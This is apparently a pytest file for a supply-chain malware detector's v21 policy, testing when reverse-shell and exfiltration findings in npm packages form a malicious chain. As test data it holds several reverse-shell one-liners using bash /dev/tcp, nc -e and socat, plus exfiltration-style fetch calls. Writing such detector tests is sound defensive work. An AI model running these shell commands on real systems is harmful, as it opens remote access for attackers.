"""Policy v21: string matches no longer complete a chain on their own.

SAST_HIGH_CONFIDENCE_TIER_CHAIN and NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE can match CLIs
and SDK bundles: a socat error message and an egress probe read as reverse shells, and any
bundle with an env var, a base64 helper, a templated URL and `fetch(` reads as an
exfiltration file.
"""

from __future__ import annotations

import pytest
from hyena_contracts import VerdictLabel

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_local import make_input

TIER = "SAST_HIGH_CONFIDENCE_TIER_CHAIN"
OBFUSCATED = "NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE"


@pytest.mark.parametrize(
    "excerpt",
    [
        "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
        "sh -i",
        "exec 5<>/dev/tcp/203.0.113.9/4444",
        "nc 203.0.113.9 4444 -e /bin/sh",
        "socat tcp:203.0.113.9:4444 EXEC:/bin/bash",
    ],
)
def test_an_interactive_reverse_shell_is_still_a_chain(excerpt: str) -> None:
    value, _ = make_input()
    _sast(value, "reverse-shell", excerpt=excerpt, tier="high_confidence")

    assert TIER in _rules(value)


@pytest.mark.parametrize(
    "excerpt",
    [
        # two CLI packages: an error message about a missing relay binary.
        "errors3.push(`socat not executable at ${socatPath}`);",
        # a hiring-tool package: a sandbox checking that it cannot reach the internet.
        'timeout 5 bash -c "echo > /dev/tcp/1.1.1.1/443" && echo IP_REACHED',
    ],
)
def test_a_reverse_shell_word_in_a_message_or_probe_is_not(excerpt: str) -> None:
    value, _ = make_input()
    _sast(value, "reverse-shell", excerpt=excerpt, tier="high_confidence")

    assert TIER not in _rules(value)


def test_a_high_confidence_finding_only_the_broad_scan_reached_is_not() -> None:
    value, _ = make_input()
    _sast(
        value,
        "reverse-shell",
        excerpt="bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
        tier="high_confidence",
        entry_point="broad",
    )

    assert TIER not in _rules(value)


@pytest.mark.parametrize("signal_type", ["session-start-hook", "claude-agent-config-injection"])
def test_an_agent_tool_installing_its_own_hook_is_not(signal_type: str) -> None:
    value, _ = make_input()
    _sast(value, signal_type, tier="high_confidence", entry_point="postinstall")

    assert TIER not in _rules(value)


def _bundle_links(value, *, line: int = 10) -> None:
    _sast(value, "reads-env-vars", line=line, excerpt="const debug = process.env.DEBUG;")
    _sast(value, "base64-decode", line=line + 5, excerpt='Buffer.from(value, "base64")')
    _sast(value, "outbound-http-request", line=line + 9, excerpt='fetch("https://api.invalid/v1")')


def test_four_links_without_a_destination_are_not_an_exfiltration_file() -> None:
    value, _ = make_input()
    _bundle_links(value)

    assert OBFUSCATED not in _rules(value, VerdictLabel.MALICIOUS)


def test_an_environment_dump_is_not_a_destination() -> None:
    """A debug logger's `Object.keys(process.env)` (a workflow-automation piece) is one."""

    value, _ = make_input()
    _bundle_links(value)
    _sast(value, "env-dump", line=12, excerpt="Object.keys(process.env)", tier="credential")

    assert OBFUSCATED not in _rules(value, VerdictLabel.MALICIOUS)


@pytest.mark.parametrize(
    ("signal_type", "tier"),
    [("telegram-exfil", "exfil"), ("webhook-bin", "exfil"), ("ip-discovery-service", "context")],
)
def test_four_links_with_a_destination_in_the_same_file_are(signal_type: str, tier: str) -> None:
    value, _ = make_input()
    _bundle_links(value)
    _sast(
        value,
        signal_type,
        line=14,
        excerpt='fetch("https://destination.invalid")',
        tier=tier,
        flow={"destination_host": "destination.invalid"},  # v60
    )

    assert OBFUSCATED in _rules(value, VerdictLabel.MALICIOUS)


def test_a_destination_in_another_file_does_not_count() -> None:
    value, _ = make_input()
    _bundle_links(value)
    _sast(
        value,
        "telegram-exfil",
        location="dist/other.js",
        line=14,
        excerpt='fetch("https://api.telegram.org/bot1/sendMessage")',
        tier="exfil",
    )

    assert OBFUSCATED not in _rules(value, VerdictLabel.MALICIOUS)
